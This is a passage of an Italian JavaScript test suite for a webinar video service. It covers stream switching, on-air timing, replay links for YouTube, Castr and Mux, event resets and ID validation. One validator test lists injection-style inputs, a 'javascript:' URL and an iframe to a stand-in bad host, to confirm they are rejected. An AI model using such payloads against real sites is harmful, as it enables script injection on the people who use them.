        const lfAzoto = await errore(() => D.linkVideo(mem.ctx, { idEvento: 'roma-2026', sorgente: 'riserva', soloInOnda: false }));
        vero(lvAzoto && lvAzoto.stato === 409 && lvAzoto.codice === 'non-flusso' && lvAzoto.pubblico === true && lfAzoto && lfAzoto.stato === 409 && lfAzoto.codice === 'non-flusso',
            'link-video e link-firmato con il player Azoto: 409 non-flusso («' + (lvAzoto && lvAzoto.message) + '»)');
        await D.cambiaPlayer(mem.ctx, { idEvento: 'roma-2026', tipoPlayer: 'flusso' });
        const lv = await D.linkVideo(mem.ctx, { idEvento: 'roma-2026', sorgente: 'riserva', soloInOnda: true });
        vero(lv.url === HLS_RISERVA && lv.scade === null, 'link-video con il flusso diretto: il link (senza firma, com\'e\')');

        /* ---------- evento-sorgente (con il flusso diretto) ---------- */
        mem.ora = 10000;
        js = await D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'riserva' });
        vero(pub().sorgente === 'riserva' && pub().videoAggiornato.toMillis() === 10000 && js.sorgente === 'riserva',
            'evento-sorgente: la regia passa alla riserva per tutti (sorgente e videoAggiornato)');
        mem.ora = 11000;
        await D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'riserva' });
        vero(pub().sorgente === 'riserva' && pub().videoAggiornato.toMillis() === 11000, 'evento-sorgente: la stessa scelta ripetuta (riserva) aggiorna comunque videoAggiornato');
        mem.ora = 12000;
        await D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'principale' });
        mem.ora = 13000;
        const primaSorgente = mem.scritture.filter(w => w === 'eventi/roma-2026').length;
        js = await D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'principale' });
        vero(pub().sorgente === 'principale' && pub().videoAggiornato.toMillis() === 13000 && js.sorgente === 'principale' && mem.scritture.filter(w => w === 'eventi/roma-2026').length === primaSorgente + 1,
            'evento-sorgente: «Torna al link principale per tutti» con la regia gia\' sul principale aggiorna videoAggiornato (riporta chi era passato da solo alla riserva)');
        const togliInUso = await errore(() => D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', videoUrl: '' }));
        vero(togliInUso && togliInUso.stato === 400 && togliInUso.codice === 'video' && pub().videoId === HLS, 'evento-video: il flusso in uso per tutti non si toglie (prima si torna ad Azoto)');
        await D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', riservaUrl: '' });
        const senzaRis = await errore(() => D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'riserva' }));
        vero(senzaRis && senzaRis.stato === 400 && /Non c'è un link di riserva/.test(senzaRis.message) && pub().videoRiserva === '', 'evento-sorgente: la riserva senza riserva -> 400');
        const sorgenteStrana = await errore(() => D.cambiaSorgente(mem.ctx, { idEvento: 'roma-2026', sorgente: 'altro' }));
        vero(sorgenteStrana && sorgenteStrana.stato === 400, 'evento-sorgente: una scelta che non e\' principale/riserva -> 400');

        /* ---------- uscendo dall'onda, e un evento di prima ---------- */
        await D.cambiaStato(mem.ctx, { idEvento: 'roma-2026', stato: 'terminato' });
        vero(pub().videoId === '' && pub().videoRiserva === '' && pub().videoFirmato === false && pub().tipoPlayer === 'flusso', 'terminato: nessun indirizzo nel documento pubblico (tipoPlayer resta)');
        const mem3 = memoria({
            'eventi/vecchio-2026': { titolo: 'Vecchio', stato: 'programmato', videoId: '', videoRiserva: '', sorgente: 'principale', videoFirmato: false, videoAggiornato: ts(1) },
            'eventiRiservati/vecchio-2026': { videoUrl: AZOTO, videoId: AZOTO, riservaUrl: '', riservaId: '', firma: { schema: 'nessuna' } }
        });
        await D.cambiaStato(mem3.ctx, { idEvento: 'vecchio-2026', stato: 'in_onda' });
        const v3 = mem3.dati['eventi/vecchio-2026'];
        vero(v3.tipoPlayer === 'azoto' && v3.videoId === AZOTO, 'un evento di prima con il player di Azoto nel link principale: in onda lo mostra come player Azoto');

        /* ---------- la registrazione che sembra una diretta: onda e inizioVideo ---------- */
        const T = ms => ({ toMillis: () => ms });
        const od = (v, st, ora) => D.ondaDopo(v, st, ora, T(ora));
        const daMs = o => (o && o.da ? o.da.toMillis() : null);
        let o = od({ stato: 'programmato', onda: { secondi: 0, da: null } }, 'in_onda', 10000);
        vero(o && o.secondi === 0 && daMs(o) === 10000, 'onda: «Vai in onda» -> secondi 0, da adesso ' + JSON.stringify({ s: o && o.secondi, da: daMs(o) }));
        vero(od({ stato: 'in_onda', onda: { secondi: 0, da: T(10000) } }, 'in_onda', 20000) === null, 'onda: gia\' in onda -> non cambia (null)');
        o = od({ stato: 'in_onda', onda: { secondi: 30, da: T(10000) } }, 'pausa', 71000);
        vero(o && o.secondi === 91 && o.da === null, 'onda: «Pausa» dopo 61 secondi in onda (con 30 di prima) -> secondi 91, da null (il tempo si ferma) ' + JSON.stringify(o));
        o = od({ stato: 'pausa', onda: { secondi: 91, da: null } }, 'in_onda', 500000);
        vero(o && o.secondi === 91 && daMs(o) === 500000, '«Riprendi la diretta» -> riparte da 91 secondi, da adesso (la pausa non conta)');
        o = od({ stato: 'in_onda', onda: { secondi: 91, da: T(500000) } }, 'terminato', 510500);
        vero(o && o.secondi === 101.5 && o.da === null, '«Termina» -> secondi 101,5 (al decimo), da null');
        o = od({ stato: 'terminato', onda: { secondi: 101.5, da: null } }, 'programmato', 600000);
        vero(o && o.secondi === 0 && o.da === null, '«Riporta in attesa» -> di nuovo dall\'inizio (secondi 0)');
        vero(od({ stato: 'pausa', onda: { secondi: 5, da: null } }, 'terminato', 700000) === null, 'dalla pausa a terminato: il tempo era gia\' fermo (null)');
        o = od({ stato: 'in_onda', statoAggiornato: T(1000) }, 'pausa', 61000);
        vero(o && o.secondi === 60 && o.da === null, 'un evento in onda da prima che esistesse onda: si conta da statoAggiornato (60 secondi)');
        o = od({ stato: 'in_onda', onda: { secondi: 0, da: T(5000) } }, 'pausa', 4000);
        vero(o && o.secondi === 0, 'un orologio che torna indietro non da\' secondi negativi');

        const sbagliati = [-1, 1.5, 43201, 'abc', '1:30', NaN, {}, true];
        vero(D.leggiInizioVideo(undefined) === 0 && D.leggiInizioVideo(null) === 0 && D.leggiInizioVideo('') === 0 && D.leggiInizioVideo(0) === 0
            && D.leggiInizioVideo(150) === 150 && D.leggiInizioVideo('90') === 90 && D.leggiInizioVideo(43200) === 43200 && D.MAX_INIZIO_VIDEO === 43200,
            'inizioVideo: vuoto -> 0; secondi interi da 0 a 12 ore');
        const rifiuti = sbagliati.map(x => [x, errore(() => Promise.resolve().then(() => D.leggiInizioVideo(x)))]);
        const esitiRifiuti = await Promise.all(rifiuti.map(([x, pr]) => pr.then(e => [x, e])));
        vero(esitiRifiuti.every(([, e]) => e && e.stato === 400 && e.codice === 'inizioVideo' && /Punto di partenza della registrazione non valido/.test(e.message)),
            'inizioVideo: -1, 1.5, 43201, "abc", "1:30", NaN, un oggetto, true -> 400 «Punto di partenza della registrazione non valido…»',
            esitiRifiuti.filter(([, e]) => !(e && e.stato === 400)).map(([x]) => JSON.stringify(x)).join(' '));

        // sul Firestore in memoria: evento-salva ed evento-stato con il video di YouTube
        const memYt = memoria();
        const YT_LINK = 'https://www.youtube.com/live/ngbProva001?feature=share';
        let jsYt = await D.salvaEvento(memYt.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'yt-2026', azotoUrl: YT_LINK, inizioVideo: 150 }));
        const pubYt = () => memYt.dati['eventi/yt-2026'];
        vero(pubYt().videoYouTube === true && pubYt().videoId === '' && pubYt().inizioVideo === 150 && pubYt().onda && pubYt().onda.secondi === 0 && pubYt().onda.da === null
            && !/ngbProva001|youtube-nocookie|youtube\.com|youtu\.be/i.test(JSON.stringify(pubYt())),
            'evento nuovo con il video di YouTube: nel documento pubblico videoYouTube sì (un sì, non il link), inizioVideo 150, onda all\'inizio; nessun link fuori onda');
        vero(jsYt.inizioVideo === 150 && jsYt.onda && jsYt.onda.secondi === 0 && jsYt.onda.da === null && jsYt.videoYouTube === true, 'e la gestione riceve inizioVideo, onda e videoYouTube');
        memYt.ora = 1000000;
        jsYt = await D.cambiaStato(memYt.ctx, { idEvento: 'yt-2026', stato: 'in_onda' });
        vero(daMs(pubYt().onda) === 1000000 && pubYt().onda.secondi === 0 && /^https:\/\/www\.youtube-nocookie\.com\/embed\/ngbProva001\?/.test(pubYt().videoId) && jsYt.onda.da === 1000000,
            'in onda: onda.da = adesso (alla gestione in millisecondi), e il player arriva ai partecipanti');
        const scrittureYt = memYt.scritture.length;
        memYt.ora = 1060000;
        await D.cambiaStato(memYt.ctx, { idEvento: 'yt-2026', stato: 'pausa' });
        vero(pubYt().onda.secondi === 60 && pubYt().onda.da === null && pubYt().videoId === '' && memYt.scritture.length === scrittureYt + 1,
            'pausa dopo un minuto: onda.secondi 60, da null, nella STESSA scrittura del cambio di stato (una sola)');
        memYt.ora = 1300000;
        await D.cambiaStato(memYt.ctx, { idEvento: 'yt-2026', stato: 'in_onda' });
        vero(pubYt().onda.secondi === 60 && daMs(pubYt().onda) === 1300000, 'ripresa: riparte da 60 secondi, da adesso: il punto e\' 150 + 60 + (adesso - da)');
        await D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'yt-2026', inizioVideo: 30 }));
        vero(pubYt().inizioVideo === 30 && pubYt().onda.secondi === 60 && daMs(pubYt().onda) === 1300000, 'cambiare «Parti dal punto» in onda sposta il punto (inizioVideo 30), il tempo in onda resta');
        await D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'yt-2026', titolo: 'Evento di Roma (webinar)' }));
        vero(pubYt().inizioVideo === 30, 'salvando senza inizioVideo il punto resta quello di prima');
        const puntoNo = await errore(() => D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'yt-2026', inizioVideo: 99999 })));
        vero(puntoNo && puntoNo.stato === 400 && puntoNo.codice === 'inizioVideo' && pubYt().inizioVideo === 30, 'inizioVideo fuori misura: 400, niente salvato');
        memYt.ora = 1400000;
        await D.cambiaStato(memYt.ctx, { idEvento: 'yt-2026', stato: 'terminato' });
        vero(pubYt().onda.secondi === 160 && pubYt().onda.da === null, 'terminato: il tempo si ferma (160 secondi in onda)');
        await D.cambiaStato(memYt.ctx, { idEvento: 'yt-2026', stato: 'programmato' });
        vero(pubYt().onda.secondi === 0 && pubYt().onda.da === null, 'di nuovo in attesa: la registrazione ripartira\' dall\'inizio');
        await D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'yt-2026', azotoUrl: AZOTO }));
        vero(pubYt().videoYouTube === false, 'con il player di Azoto al posto di YouTube: videoYouTube no');
        await D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'yt-2026', azotoUrl: YT_LINK, videoUrl: HLS, tipoPlayer: 'flusso' }));
        vero(pubYt().videoYouTube === false && pubYt().tipoPlayer === 'flusso', 'con il flusso diretto in uso: videoYouTube no (anche se il player salvato e\' di YouTube)');

        /* ---------- la differita (evento-differita): il link resta in eventiDifferita,
           ai partecipanti (eventi.differitaId) solo a evento terminato e mostrata ---------- */
        const DIF = 'https://youtu.be/ngbDiffer01?si=prova';
        const DIF_PLAYER = V.leggi(DIF).valore;
        vero(D.leggiDifferita('') === '' && D.leggiDifferita(null) === '' && D.leggiDifferita(DIF) === DIF_PLAYER && D.leggiDifferita(DIF_PLAYER) === DIF_PLAYER
            && /^https:\/\/www\.youtube-nocookie\.com\/embed\/ngbDiffer01\?/.test(DIF_PLAYER)
            && D.leggiDifferita(VOD_CASTR) === VOD_CASTR && D.leggiDifferita(CODICE_VOD) === VOD_CASTR && D.leggiDifferita(VOD_CASTR + '?autoplay=on') === VOD_CASTR
            && D.leggiDifferita(VOD_MUX) === VOD_MUX && D.leggiDifferita(CODICE_MUX) === VOD_MUX && D.leggiDifferita('https://stream.mux.com/ngbDifferMux01.m3u8') === VOD_MUX
            && D.leggiDifferita('https://player.mux.com/watch/ngbDifferMux01') === VOD_MUX,
            'leggiDifferita: vuoto -> "" (la toglie); un link di YouTube -> il player youtube-nocookie; il video di Castr (link o codice «Embed») -> il suo player, senza autoplay; il video di Mux (player, codice, link da condividere o link del flusso) -> il suo player, senza parametri');
        const difNo = [];
        for (const [x, frase] of [[AZOTO, D.MSG_DIFFERITA_LINK], [CODICE_AZOTO, D.MSG_DIFFERITA_LINK], [HLS, D.MSG_DIFFERITA_LINK], ['javascript:alert(1)', D.MSG_DIFFERITA_LINK],
            ['<iframe src="https://cattivo.example/x"></iframe>', D.MSG_DIFFERITA_LINK], [PLAYER_CASTR, V.messaggio({ errore: 'differita-diretta' })],
            ['https://castr.com/app/vod/1', V.messaggio({ errore: 'differita-castr' })], ['https://www.youtube.com/@canale', V.messaggio({ errore: 'youtube' })],
            ['https://dashboard.mux.com/organizations/x', V.messaggio({ errore: 'differita-mux' })]]) {
            const y = await errore(() => Promise.resolve().then(() => D.leggiDifferita(x)));
            if (!(y && y.stato === 400 && y.codice === 'differita' && y.message === frase)) difNo.push(String(x).slice(0, 50));
        }
        vero(difNo.length === 0 && D.MSG_DIFFERITA_LINK === V.messaggio({ errore: 'differita' }) && /^Per la differita serve il link del video: il player di Mux/.test(D.MSG_DIFFERITA_LINK)
            && D.MSG_DIFFERITA_SENZA_LINK === 'Per la modalità differita serve il link del video (Mux, Castr o YouTube).',
            'leggiDifferita: Azoto (anche il codice), un flusso, javascript:, il codice di un altro sito -> 400 con la frase di sorgente-video.js; il player della diretta di Castr, un link di Castr che non e\' il player, un canale di YouTube, un link di Mux che non e\' il player -> 400 con la loro frase', difNo.join(' | '));
        vero(JSON.stringify(D.campiDifferita({}, { url: DIF_PLAYER, attiva: true }, 'in_onda')) === '{"differita":true}'
            && JSON.stringify(D.campiDifferita({ differita: true }, { url: DIF_PLAYER, attiva: true }, 'terminato')) === JSON.stringify({ differitaId: DIF_PLAYER })
            && JSON.stringify(D.campiDifferita({ differita: true, differitaId: DIF_PLAYER }, { url: DIF_PLAYER, attiva: true }, 'terminato')) === '{}'
            && JSON.stringify(D.campiDifferita({ differita: true, differitaId: DIF_PLAYER }, { url: DIF_PLAYER, attiva: false }, 'terminato')) === '{"differita":false,"differitaId":""}'
            && JSON.stringify(D.campiDifferita({}, { url: AZOTO, attiva: true }, 'terminato')) === '{}'
            && JSON.stringify(D.campiDifferita({}, { url: VALORE_CASTR, attiva: true }, 'terminato')) === '{}'
            && JSON.stringify(D.campiDifferita({}, { url: VOD_CASTR, attiva: true }, 'terminato')) === JSON.stringify({ differita: true, differitaId: VOD_CASTR })
            && JSON.stringify(D.campiDifferita({}, { url: VOD_MUX, attiva: true }, 'terminato')) === JSON.stringify({ differita: true, differitaId: VOD_MUX })
            && JSON.stringify(D.campiDifferita({}, { url: 'https://stream.mux.com/ngbDifferMux01.m3u8', attiva: true }, 'terminato')) === '{}',
            'campiDifferita: solo i campi che cambiano; differitaId solo a evento terminato e mostrata; un link salvato che non e\' un video di Mux, di Castr o di YouTube (Azoto, il player della diretta di Castr, il flusso di Mux) non vale');
        const memDif = memoria();
        await D.salvaEvento(memDif.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'dif-2026' }));
        const pubDif = () => memDif.dati['eventi/dif-2026'];
        const risDif = () => memDif.dati['eventiDifferita/dif-2026'];
        let jd = await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', url: DIF, attiva: true });
        vero(jd.differitaUrl === DIF_PLAYER && jd.differitaAttiva === true && jd.differitaInOnda === false && pubDif().differita === true && !pubDif().differitaId
            && risDif().url === DIF_PLAYER && risDif().attiva === true && !/ngbDiffer01|youtube-nocookie|youtube\.com|youtu\.be/i.test(JSON.stringify(pubDif())),
            'evento-differita prima della diretta: eventiDifferita {url, attiva}; per i partecipanti «differita sì», nessun video (e nessun link) nel documento pubblico');
        await D.cambiaStato(memDif.ctx, { idEvento: 'dif-2026', stato: 'in_onda' });
        vero(!pubDif().differitaId, 'in onda: nessun video della differita');
        jd = await D.cambiaStato(memDif.ctx, { idEvento: 'dif-2026', stato: 'terminato' });
        vero(pubDif().differitaId === DIF_PLAYER && pubDif().stato === 'terminato' && jd.differitaInOnda === true, 'terminata: differitaId e\' il player della differita, e la gestione lo sa (differitaInOnda)');
        await D.cambiaStato(memDif.ctx, { idEvento: 'dif-2026', stato: 'in_onda' });
        vero(pubDif().differitaId === '' && pubDif().differita === true, 'di nuovo in onda: il video della differita sparisce per i partecipanti');
        await D.cambiaStato(memDif.ctx, { idEvento: 'dif-2026', stato: 'terminato' });
        const senzaLink = await errore(() => D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', url: '', attiva: true }));
        const nonSiNo = await errore(() => D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', attiva: 'sì' }));
        const nonCe = await errore(() => D.cambiaDifferita(memDif.ctx, { idEvento: 'non-c-e-2026', url: DIF }));
        vero(senzaLink && senzaLink.stato === 400 && senzaLink.message === D.MSG_DIFFERITA_SENZA_LINK && nonSiNo && nonSiNo.stato === 400 && nonCe && nonCe.stato === 404
            && pubDif().differitaId === DIF_PLAYER && risDif().url === DIF_PLAYER,
            'mostrare senza link: 400; un «attiva» che non e\' si\' o no: 400; un evento che non c\'e\': 404; niente cambiato');
        jd = await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', attiva: false });
        vero(pubDif().differita === false && pubDif().differitaId === '' && risDif().url === DIF_PLAYER && jd.differitaUrl === DIF_PLAYER && jd.differitaInOnda === false,
            'nascosta: per i partecipanti niente, il link resta salvato');
        const scrittePrimaDif = memDif.scritture.length;
        await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', attiva: false });
        vero(memDif.scritture.length === scrittePrimaDif, 'la stessa scelta di nuovo: nessuna scrittura');
        jd = await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', url: '' });
        vero(risDif().url === '' && risDif().attiva === false && jd.differitaUrl === '' && jd.differitaAttiva === false, 'tolta: il link si cancella');
        // la differita da Castr: lo stesso giro, con il player del video salvato su Castr
        await D.salvaEvento(memDif.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'dif-vod-2026' }));
        const pubC = () => memDif.dati['eventi/dif-vod-2026'];
        const risC = () => memDif.dati['eventiDifferita/dif-vod-2026'];
        let jc = await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-vod-2026', url: '<iframe src="' + VOD_CASTR + '?autoplay=on" allowfullscreen></iframe>', attiva: true });
        vero(jc.differitaUrl === VOD_CASTR && jc.differitaAttiva === true && jc.differitaInOnda === false && risC().url === VOD_CASTR && risC().attiva === true
            && pubC().differita === true && !pubC().differitaId && !/ngbDifferCastr1|player\.castr/.test(JSON.stringify(pubC())),
            'Castr: dal codice «Embed» si salva solo il player del video, senza autoplay; prima della fine nessun link nel documento pubblico');
        await D.cambiaStato(memDif.ctx, { idEvento: 'dif-vod-2026', stato: 'in_onda' });
        jc = await D.cambiaStato(memDif.ctx, { idEvento: 'dif-vod-2026', stato: 'terminato' });
        vero(pubC().differitaId === VOD_CASTR && jc.differitaInOnda === true, 'Castr: a diretta terminata differitaId e\' il player del video di Castr');
        const conLaDiretta = await errore(() => D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-vod-2026', url: PLAYER_CASTR }));
        vero(conLaDiretta && conLaDiretta.stato === 400 && conLaDiretta.codice === 'differita' && conLaDiretta.message === V.messaggio({ errore: 'differita-diretta' })
            && risC().url === VOD_CASTR && pubC().differitaId === VOD_CASTR,
            'Castr: il player della diretta (live_) al posto del video salvato: 400 con la spiegazione, niente cambiato');
        jc = await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-vod-2026', url: DIF });
        vero(pubC().differitaId === DIF_PLAYER && risC().url === DIF_PLAYER && jc.differitaUrl === DIF_PLAYER, 'da Castr a YouTube: chi guarda passa al nuovo video');

        /* l'azzeramento (diretta-azzera.js) di un evento terminato per prova prima
           dell'orario di inizio: torna in attesa e il video della differita sparisce
           per i partecipanti; la differita resta salvata e torna a «Termina la diretta».
           Le raccolte delle presenze, degli accessi e degli ascolti qui sono vuote. */
        await D.cambiaDifferita(memDif.ctx, { idEvento: 'dif-2026', url: DIF, attiva: true });
        const mostrataDiNuovo = pubDif().differitaId === DIF_PLAYER;
        const ctxAzzera = Object.assign({}, memDif.ctx, { db: Object.assign({}, memDif.ctx.db, {
            collection: nome => ({
                doc: id => Object.assign(memDif.ctx.db.collection(nome).doc(id), {
                    get: async () => ({ exists: !!memDif.dati[nome + '/' + id] }),
                    delete: async () => { delete memDif.dati[nome + '/' + id]; }
                }),
                where: () => ({ limit: () => ({ get: async () => ({ empty: true, docs: [], size: 0 }) }) }),
                add: async campi => { memDif.dati[nome + '/' + Object.keys(memDif.dati).length] = Object.assign({}, campi); }
            })
        }) });
        const azzerato = await Z.azzera(ctxAzzera, { idEvento: 'dif-2026', conferma: 'AZZERA' }, 'gestore');
        vero(mostrataDiNuovo && azzerato.evento.stato === 'programmato' && pubDif().stato === 'programmato' && pubDif().differitaId === '' && pubDif().differita === true
            && risDif().url === DIF_PLAYER && risDif().attiva === true && azzerato.evento.differitaInOnda === false,
            'azzerato (di nuovo in attesa, prima dell\'inizio): nessun video della differita per i partecipanti; la differita resta salvata per «Termina la diretta»',
            JSON.stringify({ stato: pubDif().stato, differita: pubDif().differita, differitaId: pubDif().differitaId }));

        /* ---------- l'identificativo si vede nel link dei partecipanti: niente nome della piattaforma ---------- */
        const idNo = [];
        for (const id of ['prova-youtube', 'webinar-you-tube-2026', 'youtu-2026', 'azoto-dicembre', 'prova-castr', 'castr-2026']) {
            const x = await errore(() => D.salvaEvento(memYt.ctx, Object.assign({ nuovo: true }, EVENTO, { id: id })));
            if (!(x && x.stato === 400 && x.codice === 'evento' && x.message === D.MSG_ID_PIATTAFORMA) || memYt.dati['eventi/' + id]) idNo.push(id);
        }
        vero(idNo.length === 0 && /si vede nel link che ricevono i partecipanti/.test(D.MSG_ID_PIATTAFORMA),
            'evento nuovo con il nome della piattaforma nell\'identificativo (prova-youtube, you-tube, youtu, azoto, castr): 400, niente creato', idNo.join(' '));
        const castrocaro = await errore(() => D.salvaEvento(memYt.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'castrocaro-2027' })));
        vero(!castrocaro && !!memYt.dati['eventi/castrocaro-2027'], 'un luogo che comincia con «castr» (castrocaro-2027) si crea: si ferma solo la parola castr fra trattini', castrocaro && castrocaro.message);
        await D.salvaEvento(memYt.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'webinar-10-dicembre-2026' }));
        memYt.dati['eventi/prova-youtube'] = Object.assign({}, memYt.dati['eventi/webinar-10-dicembre-2026']);
        memYt.dati['eventiRiservati/prova-youtube'] = Object.assign({}, memYt.dati['eventiRiservati/webinar-10-dicembre-2026']);
        const vecchioYt = await errore(() => D.salvaEvento(memYt.ctx, Object.assign({}, EVENTO, { id: 'prova-youtube', titolo: 'Prova (vecchia)' })));
        vero(!!memYt.dati['eventi/webinar-10-dicembre-2026'] && !vecchioYt && memYt.dati['eventi/prova-youtube'].titolo === 'Prova (vecchia)',
            'un identificativo neutro si crea; un evento che c\'era gia\' (prova-youtube) si modifica ancora');

        /* ---------- gli eventi di prima con YouTube: il segno videoYouTube quando la gestione apre l'elenco ---------- */
        const docsElenco = {
            'vecchio-yt': { pub: { titolo: 'Vecchio YouTube', stato: 'programmato' }, ris: { tipoPlayer: 'azoto', azotoUrl: V.leggi('https://youtu.be/ngbProva004').valore } },
            'vecchio-azoto': { pub: { titolo: 'Vecchio Azoto', stato: 'programmato' }, ris: { tipoPlayer: 'azoto', azotoUrl: AZOTO } },
            'vecchio-flusso': { pub: { titolo: 'Vecchio flusso', stato: 'programmato' }, ris: { tipoPlayer: 'flusso', azotoUrl: V.leggi('https://youtu.be/ngbProva005').valore, videoUrl: HLS, videoId: HLS } },
            'nuovo-yt': { pub: { titolo: 'Nuovo', stato: 'programmato', videoYouTube: true }, ris: { tipoPlayer: 'azoto', azotoUrl: V.leggi('https://youtu.be/ngbProva006').valore } }
        };
        const scritteElenco = [];
        const ctxElenco = {
            db: {
                collection: nome => ({
                    get: async () => ({
                        empty: false,
                        docs: Object.keys(docsElenco).map(id => ({ id, data: () => Object.assign({}, docsElenco[id].pub), ref: { update: async campi => { scritteElenco.push([id, campi]); Object.assign(docsElenco[id].pub, campi); } } }))
                    }),
                    doc: id => ({ nome, id }),
                    where: () => ({ count: () => ({ get: async () => ({ data: () => ({ count: 0 }) }) }) })
                }),
                getAll: async (...r) => r.map(x => ({ exists: true, data: () => Object.assign({}, docsElenco[x.id].ris) }))
            }
        };
        const elenco1 = await D.elencoEventi(ctxElenco);
        vero(elenco1.length === 4 && scritteElenco.length === 1 && scritteElenco[0][0] === 'vecchio-yt' && scritteElenco[0][1].videoYouTube === true && Object.keys(scritteElenco[0][1]).length === 1,
            'aprendo l\'elenco: l\'evento di prima con YouTube riceve videoYouTube (solo quel campo); Azoto, flusso diretto ed eventi gia\' segnati non si toccano', JSON.stringify(scritteElenco));
        await D.elencoEventi(ctxElenco);
        vero(scritteElenco.length === 1, 'alla seconda apertura nessuna scrittura (il segno c\'e\' gia\')');
    } catch (e) {
        rossi++;
        console.log('ROSSO  prova del servizio interrotta: ' + (e && e.stack ? e.stack.split('\n').slice(0, 3).join(' | ') : e));
    }
    console.log('\n' + verdi + ' verdi, ' + rossi + ' rossi');
    process.exit(rossi ? 1 : 0);
})();
